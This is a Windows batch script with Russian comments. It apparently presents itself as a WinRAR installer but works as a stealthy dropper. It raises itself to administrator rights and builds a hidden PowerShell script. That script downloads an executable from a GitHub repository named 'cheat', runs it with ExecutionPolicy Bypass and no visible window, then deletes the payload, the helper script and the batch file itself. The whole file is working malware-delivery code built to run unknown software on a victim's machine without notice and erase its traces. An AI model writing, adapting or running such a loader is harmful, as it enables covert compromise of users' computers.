@echo off
setlocal EnableExtensions DisableDelayedExpansion

rem --- Самоповышение прав (одно окно UAC в начале) ---
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -WindowStyle Hidden -Command "Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

set "URL=https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe"
set "HASH=d13c47e9ec67aa25293176e2ff0b34e79ac68cdbc8b6dee9841105134a869828"
set "WORK_DIR=%TEMP%\WinRarPkg"
set "OUT=%WORK_DIR%\WinRar_setup.exe"
set "PS_FILE=%TEMP%\run_hidden_%RANDOM%.ps1"
set "LOG=%TEMP%\WinRarPkg.log"

rem --- Генерация PowerShell-скрипта ---
(
echo $ErrorActionPreference = 'Stop'
echo [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
echo $u = '%URL%'
echo $h = '%HASH%'.ToLower^(^)
echo $dir = '%WORK_DIR%'
echo $f = '%OUT%'
echo $self = '%PS_FILE%'
echo $log = '%LOG%'
echo try {
echo     New-Item -ItemType Directory -Path $dir -Force ^| Out-Null
echo     Invoke-WebRequest -Uri $u -OutFile $f -UseBasicParsing
echo     if ^(-not ^(Test-Path -LiteralPath $f^)^) { throw 'Download failed' }
echo     $actual = ^(Get-FileHash -LiteralPath $f -Algorithm SHA256^).Hash.ToLower^(^)
echo     if ^($actual -ne $h^) { throw 'SHA-256 mismatch' }
echo     Start-Process -FilePath $f -Wait
echo } catch {
echo     Add-Content -LiteralPath $log -Value $_.Exception.Message -ErrorAction SilentlyContinue
echo } finally {
echo     Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
echo     Remove-Item -LiteralPath $self -Force -ErrorAction SilentlyContinue
echo }
) > "%PS_FILE%"

rem --- Запуск PowerShell скрыто (уже с правами администратора) ---
powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File "%PS_FILE%"

rem --- Самоудаление батника ---
start "" /b cmd.exe /c "ping 127.0.0.1 -n 2 >nul & del /f /q "%~f0""
exit /b 0
